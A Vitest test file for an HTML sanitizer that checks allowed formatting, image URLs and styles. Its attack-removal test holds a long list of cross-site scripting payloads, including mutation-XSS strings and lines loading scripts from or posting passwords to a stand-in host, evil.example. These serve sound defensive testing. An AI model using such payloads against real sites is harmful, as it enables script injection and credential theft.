// @vitest-environment jsdom
import { describe, expect, it } from "vitest";
import { plainText, renderInto, safeImageUrl, safeStyle, sanitize, sanitizeChecked } from "../src/content/sanitize";

/** Everything which may still be in sanitized HTML, as a check independent of the sanitizer's own lists. */
function expectInert(html: string): void {
  const out = sanitize(html);
  expect(out, html).not.toMatch(/<\s*(script|iframe|object|embed|svg|math|style|link|meta|base|form|template|a)\b/i);
  expect(out, html).not.toMatch(/\son[a-z]+\s*=/i);
  expect(out, html).not.toMatch(/javascript:|vbscript:|data:text|srcdoc|xlink|href/i);
  // NOTE: Sanitizing twice changes nothing.
  expect(sanitize(out), html).toBe(out);
  // NOTE: And what is shown has only allowed attributes.
  const box = document.createElement("div");
  renderInto(box, out);
  for (const el of Array.from(box.querySelectorAll("*"))) {
    for (const attr of Array.from(el.attributes)) {
      expect(["lang", "dir", "title", "style", "src", "alt", "width", "height", "colspan", "rowspan", "start", "type", "referrerpolicy", "draggable"]).toContain(
        attr.name,
      );
    }
  }
}

describe("sanitize", () => {
  it("keeps formatting, ruby, tables and images by https", () => {
    expect(sanitize("<b>bold</b> and <i>italic</i><br>H<sub>2</sub>O")).toBe("<b>bold</b> and <i>italic</i><br>H<sub>2</sub>O");
    expect(sanitize("<ruby>漢<rt>kan</rt></ruby>")).toBe("<ruby>漢<rt>kan</rt></ruby>");
    expect(sanitize("<table><tr><td colspan=2>x</td></tr></table>")).toBe('<table><tbody><tr><td colspan="2">x</td></tr></tbody></table>');
    expect(sanitize('<img src="https://example.org/cat.png" alt="A cat" width="120">')).toBe(
      '<img src="https://example.org/cat.png" alt="A cat" width="120">',
    );
    expect(sanitize('<span style="color: red; font-size: 120%">x</span>')).toBe('<span style="color: red; font-size: 120%">x</span>');
  });

  it("keeps plain text as text", () => {
    expect(sanitize("a < b & c > d")).toBe("a &lt; b &amp; c &gt; d");
    expect(sanitize("&lt;script&gt;alert(1)&lt;/script&gt;")).toBe("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(plainText("&lt;b&gt; <b>x</b>")).toBe("<b> x");
  });

  it("removes scripts and everything active", () => {
    const attacks = [
      "<script>alert(1)</script>",
      "<SCRIPT SRC=//evil.example/x.js></SCRIPT>",
      "<img src=x onerror=alert(1)>",
      '<img src="https://example.org/a.png" onerror="alert(1)" onload="alert(2)">',
      '<img src="javascript:alert(1)">',
      '<img src="  JaVaScRiPt:alert(1)">',
      '<img src="https://example.org/a.png" srcset="javascript:alert(1)">',
      '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
      '<a href="javascript:alert(1)">click</a>',
      '<a href="https://evil.example">click</a>',
      "<svg onload=alert(1)><circle r=5></svg>",
      "<svg><script>alert(1)</script></svg>",
      '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
      '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
      '<iframe src="https://evil.example"></iframe>',
      '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
      '<object data="https://evil.example/x.swf"></object>',
      '<embed src="https://evil.example/x.swf">',
      "<style>body{display:none}</style>",
      '<link rel="stylesheet" href="https://evil.example/x.css">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
      '<base href="https://evil.example/">',
      '<form action="https://evil.example"><input name="password"><button>Send</button></form>',
      "<template><script>alert(1)</script></template>",
      '<div onclick="alert(1)" onmouseover="alert(2)">x</div>',
      '<p id="x" class="primary" data-x="y" tabindex="1" contenteditable>x</p>',
      '<details open ontoggle="alert(1)">x</details>',
      '<video><source onerror="alert(1)"></video>',
      '<audio src="x" onerror="alert(1)"></audio>',
      '<body onload="alert(1)">',
      // NOTE: The classic mutation XSS, which turns harmless on a second parse.
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
      "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>",
      '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
      '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
      "<!--><img src=x onerror=alert(1)>-->",
      '<div style="background-image: url(javascript:alert(1))">x</div>',
      '<div style="background: url(https://evil.example/track.png)">x</div>',
      '<div style="width: expression(alert(1))">x</div>',
      '<div style="position: fixed; inset: 0; z-index: 9999">cover</div>',
      '<div style="color: red; behavior: url(x.htc)">x</div>',
      '<div style="color: \\72 ed">x</div>',
      '<div style="font-family: \'x\'; color: var(--evil)">x</div>',
      '<xss onafterscriptexecute="alert(1)">x</xss>',
      '<isindex action="javascript:alert(1)" type="image">',
      '<marquee onstart="alert(1)">x</marquee>',
      `${"<div>".repeat(500)}<img src=x onerror=alert(1)>`,
    ];
    for (const attack of attacks) {
      expectInert(attack);
    }
  });

  it("keeps the text of what it unwraps, and says that it took something out", () => {
    expect(sanitize('<a href="https://evil.example">click</a>')).toBe("click");
    expect(sanitize("<font color=red>red</font>")).toBe("red");
    expect(sanitize('<div style="position: fixed; color: red">x</div>')).toBe('<div style="color: red">x</div>');
    expect(sanitizeChecked("<b>fine</b> <ruby>字<rt>ji</rt></ruby>").removed).toBe(false);
    expect(sanitizeChecked('<img src="https://example.org/a.png" alt="x">').removed).toBe(false);
    expect(sanitizeChecked("<script>x</script>").removed).toBe(true);
    expect(sanitizeChecked('<b onclick="x">y</b>').removed).toBe(true);
    expect(sanitizeChecked('<span style="position: fixed; color: red">x</span>').removed).toBe(true);
  });

  it("checks the URLs of images and the styles", () => {
    expect(safeImageUrl("https://example.org/a b.png")).toBe("https://example.org/a%20b.png");
    expect(safeImageUrl("http://example.org/a.png")).toBe("http://example.org/a.png");
    expect(safeImageUrl("//example.org/a.png")).toBeNull();
    expect(safeImageUrl("/local.png")).toBeNull();
    expect(safeImageUrl("ftp://example.org/a.png")).toBeNull();
    expect(safeImageUrl("data:image/png;base64,iVBORw0KGgo=")).toBe("data:image/png;base64,iVBORw0KGgo=");
    expect(safeImageUrl("data:image/png,<svg>")).toBeNull();
    // NOTE: An SVG only as the source of an image (where no script of it runs), and only base64.
    expect(safeImageUrl("data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=")).toBe("data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=");
    expect(safeImageUrl("data:image/svg+xml,<svg onload=alert(1)>")).toBeNull();
    expect(safeImageUrl("data:image/svg+xml;utf8,<svg/>")).toBeNull();
    expect(safeStyle("color: rgb(10, 20, 30); margin: 0 auto")).toBe("color: rgb(10, 20, 30); margin: 0 auto");
    expect(safeStyle("color: red !important")).toBe("");
    expect(safeStyle("color: attr(title)")).toBe("");
    expect(safeStyle("/* x */ color: red")).toBe("");
  });

  it("builds the shown nodes without parsing markup again", () => {
    const box = document.createElement("div");
    renderInto(box, '<b>x</b><img src="https://example.org/a.png" onerror="alert(1)">');
    expect(box.querySelector("b")?.textContent).toBe("x");
    expect(box.querySelector("img")?.getAttribute("onerror")).toBeNull();
    expect(box.querySelector("img")?.ownerDocument).toBe(document);
    expect(box.querySelector("img")?.getAttribute("referrerpolicy")).toBe("no-referrer");
  });
});
